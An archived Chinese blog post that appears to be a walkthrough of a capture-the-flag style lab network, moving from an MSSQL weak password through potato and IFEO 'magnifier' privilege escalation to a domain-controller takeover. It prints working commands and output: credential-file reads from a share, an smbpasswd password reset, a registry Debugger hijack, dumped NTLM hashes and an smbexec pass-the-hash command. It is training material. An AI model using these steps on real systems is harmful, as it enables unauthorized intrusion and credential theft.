---
title: 打靶 - 春秋云境 - Tsclient
author: Zjacky
blog_name: Zjacky Blog
blog_url: https://zjackky.github.io/
source_url: https://zjackky.github.io/post/spring-and-autumn-clouds-tsclient-z1fb7zo.html
published_at: '2023-12-13'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags:
- Zjacky
- 打靶
summary: ‍ ​ ‍ Mssql扫全端口发现爆出Mssql的弱口令直接上提权工具执行命令 ​ 1[+] [brute] sqlserver 39.98.124.158 1433 sa 1qaz!QAZ ​ ‍ Powershell一句话上线CS
  ​ ‍ 烂土豆提权CS自带的提权工具都不行，测试传了一个SweetPotato​发现...
license: 版权归原作者所有
content_hash: sha256:19f5069b57f4fad8d870ce4ea0f18bae7b782d4931dc3678ab59113a7d8c0fcd
---

> **原文标题**：打靶 - 春秋云境 - Tsclient
> **作者 / 博客**：Zjacky（[Zjacky Blog](https://zjackky.github.io/)）
> **原文链接**：<https://zjackky.github.io/post/spring-and-autumn-clouds-tsclient-z1fb7zo.html>
> **发布日期**：2023-12-13 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446591.png)

​

‍

### Mssql

扫全端口发现爆出Mssql的弱口令直接上提权工具执行命令

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446934.png)

​

```xml
[+] [brute] sqlserver 39.98.124.158 1433 sa 1qaz!QAZ
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446169.png)

​

‍

Powershell一句话上线CS

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446305.png)

​

‍

### 烂土豆提权

CS自带的提权工具都不行，测试传了一个`SweetPotato`​发现缺成功了，真奇怪

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446526.png)

​

确实离谱，传个马上去利用system再次执行一遍即可成功上线system

‍

查看IP

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446683.png)

​

查看用户

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446808.png)

​

加了个用户进RDP拿到第一个flag

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446938.png)

​

‍

上传fscan打C段

```bash
[=] Load Success
[=] icmp alive
[=] dial ip4:icmp 127.0.0.1: socket: An attempt was made to access a socket in a way forbidden by its access permissions.
[=] IP: 172.22.8.15 alive
[=] IP: 172.22.8.31 alive
[=] IP: 172.22.8.18 alive
[=] IP: 172.22.8.46 alive
[=] 执行时间:3.61037s
[=] =========================
[=] 172.22.8.15:139 open NetBiosFile
[=] 172.22.8.15:445 open smb
[=] 172.22.8.15
  [>] DC01            Workstation Service
  [>] XIAORANG        Domain Name
  [>] XIAORANG        Domain Controllers
  [>] DC01            Server Service
  [>] XIAORANG        Domain Master Browser
[=] 172.22.8.31:445 open smb
[=] 172.22.8.31:139 open NetBiosFile
[=] 172.22.8.31
  [>] WIN19-CLIENT    Workstation Service
  [>] XIAORANG        Domain Name
  [>] WIN19-CLIENT    Server Service
[=] 172.22.8.15:88 open unknown/tcp
[=] 172.22.8.18:80 open http
[=] [web] http://172.22.8.18:80 | [IIS Windows Server] | [len:703] | [code:200] | [finger: Microsoft IIS | ]
[=] 172.22.8.18:445 open smb
[=] 172.22.8.18:139 open NetBiosFile
[=] 172.22.8.46:80 open http
[=] [web] http://172.22.8.46:80 | [IIS Windows Server] | [len:703] | [code:200] | [finger: Microsoft IIS | ]
[=] 172.22.8.46:445 open smb
[=] 172.22.8.46:139 open NetBiosFile
[=] 172.22.8.46
  [>] XIAORANG        Domain Name
  [>] WIN2016         Workstation Service
  [>] WIN2016         Server Service
[=] 172.22.8.15:135 open rpc
[=] 172.22.8.15:53 open dns
[=] 172.22.8.15:3389 open tls/rdp
[=] 172.22.8.18:1433 open mssql
[=] 172.22.8.31:135 open rpc
[=] 172.22.8.31:3389 open tls/rdp
[+] [brute] sqlserver 172.22.8.18 1433 sa 1qaz!QAZ
[=] 172.22.8.18:135 open rpc
[=] 172.22.8.46:135 open rpc
[=] 172.22.8.18:3389 open tls/rdp
[=] 172.22.8.46:3389 open tls/rdp
[=] end......
```

那么从上面来看是存在域的，并且存货的IP为

- 172.22.8.31 域内主机
- 172.22.8.46 域内主机
- 172.22.8.15 DC

### 共享服务

那么现在就是打域内主机，回想到之前是看到有一个特殊用户`john`​的(既然给了用户肯定有他的作用)而且在上面的扫描工具当中发现本机开放了445跟139端口，猜测存在共享服务

所以就是去在CS上以其他用户上线进行进程注入

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446074.png)

​

成功上线后查看一下共享服务

```bash
net use
dir \\TSCLIENT\C
type \\TSCLIENT\C\credential.txt
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446250.png)

​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446373.png)

​

发现给了一个域内用户密码，那么又因为刚才扫到是都开放了3389，则上代理去连域内主机的RDP即可

```bash
xiaorang.lab\Aldrich:Ald@rLMWuy7Z!#
```

发现说是密码过期要更新密码

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446499.png)

​

那只能上cmb去密码喷射了

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446623.png)

​

发现SMB也是密码过期，于是可以使用smb去修改密码

```bash
proxychains python3 smbpasswd.py xiaorang.lab/Aldrich:'Ald@rLMWuy7Z!#'@172.22.8.15 -newpass 'admin@123'
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446768.png)

​

### Smb修改密码

那么重新去登录一遍

发现直接登录DC是不可行的(可行都起飞了)

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446909.png)

​

‍

172.22.8.31

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446015.png)

​

‍

发现172.22.8.46是可以登录进去的，由于还需要横两台主机，所以在这里先进行转发上线

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446147.png)

​

### 放大镜提权

上线后尝试了一下常规提权想抓取hash，但是都失败了，后续看了一下别人的wp，发现这里用到的是`放大镜提权`​

```powershell
get-acl -path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" | fl *
```

```bash
PS C:\Users\Aldrich\Desktop> get-acl -path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Opti
ons" | fl *

PSPath                  : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentV
                          ersion\Image File Execution Options
PSParentPath            : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentV
                          ersion
PSChildName             : Image File Execution Options
PSDrive                 : HKLM
PSProvider              : Microsoft.PowerShell.Core\Registry
CentralAccessPolicyId   :
CentralAccessPolicyName :
Path                    : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentV
                          ersion\Image File Execution Options
Owner                   : NT AUTHORITY\SYSTEM
Group                   : NT AUTHORITY\SYSTEM
Access                  : {System.Security.AccessControl.RegistryAccessRule, System.Security.AccessControl.RegistryAcce
                          ssRule, System.Security.AccessControl.RegistryAccessRule, System.Security.AccessControl.Regis
                          tryAccessRule...}
Sddl                    : O:SYG:SYD:PAI(A;CIIO;KA;;;CO)(A;CI;CCDCLCSWRPRC;;;AU)(A;CI;KA;;;SY)(A;CI;KA;;;BA)(A;CI;KR;;;B
                          U)(A;CI;KR;;;AC)
AccessToString          : CREATOR OWNER Allow  FullControl
                          NT AUTHORITY\Authenticated Users Allow  SetValue, CreateSubKey, ReadKey
                          NT AUTHORITY\SYSTEM Allow  FullControl
                          BUILTIN\Administrators Allow  FullControl
                          BUILTIN\Users Allow  ReadKey
                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  ReadKey
AuditToString           :
AccessRightType         : System.Security.AccessControl.RegistryRights
AccessRuleType          : System.Security.AccessControl.RegistryAccessRule
AuditRuleType           : System.Security.AccessControl.RegistryAuditRule
AreAccessRulesProtected : True
AreAuditRulesProtected  : False
AreAccessRulesCanonical : True
AreAuditRulesCanonical  : True
```

重点关注这个内容

```bash
AccessToString          : CREATOR OWNER Allow  FullControl
                          NT AUTHORITY\Authenticated Users Allow  SetValue, CreateSubKey, ReadKey
                          NT AUTHORITY\SYSTEM Allow  FullControl
                          BUILTIN\Administrators Allow  FullControl
                          BUILTIN\Users Allow  ReadKey
                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  ReadKey
```

其实这里可以理解为Linux中的SUID ，就是这个他这个登录用户是可以修改注册表的权限，利用这个性质，修改注册表映像劫持，使用放大镜进行提权，其实也就是把本来用户主页点放大镜启动的magnify.exe替换成C:\windows\system32\cmd.exe，这样就直接提权成system了

```bash
REG ADD "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\magnify.exe" /v Debugger /t REG_SZ /d "C:\windows\system32\cmd.exe"
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446270.png)

​

点开就是system权限了，执行一下转发上线的木马即可上CS

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446816.png)

​

‍

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446972.png)

​

### PTH

紧接着因为已经是system权限了，于是就抓取hash密码看看是否存在域管的hash

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446127.png)

​

发现已经抓到域管的hash,直接PTH横向DC即可

```bash
[DC] 'xiaorang.lab' will be the domain
[DC] 'DC01.xiaorang.lab' will be the DC server
[DC] Exporting domain 'xiaorang.lab'
[rpc] Service  : ldap
[rpc] AuthnSvc : GSS_NEGOTIATE (9)
502	krbtgt	3ffd5b58b4a6328659a606c3ea6f9b63	514
1000	DC01$	edfd9bc7f992b46770192ac2061e779b	532480
500	Administrator	2c9d81bdcf3ec8b1def10328a7cc2f08	512
1103	WIN2016$	afd15b54cb6656a397256e0ee0edf5aa	16781312
1104	WIN19-CLIENT$	673fb89e10d575157b694e94b0bfff1b	16781312
1105	Aldrich	579da618cfbfa85247acf1f800a280a4	512
```

‍

```bash
proxychains python3 smbexec.py xiaorang.lab/administrator@172.22.8.15 -hashes :2c9d81bdcf3ec8b1def10328a7cc2f08
```

![image](https://zjacky-blog.oss-cn-beijing.aliyuncs.com/blog/202312131446296.png)

​

‍
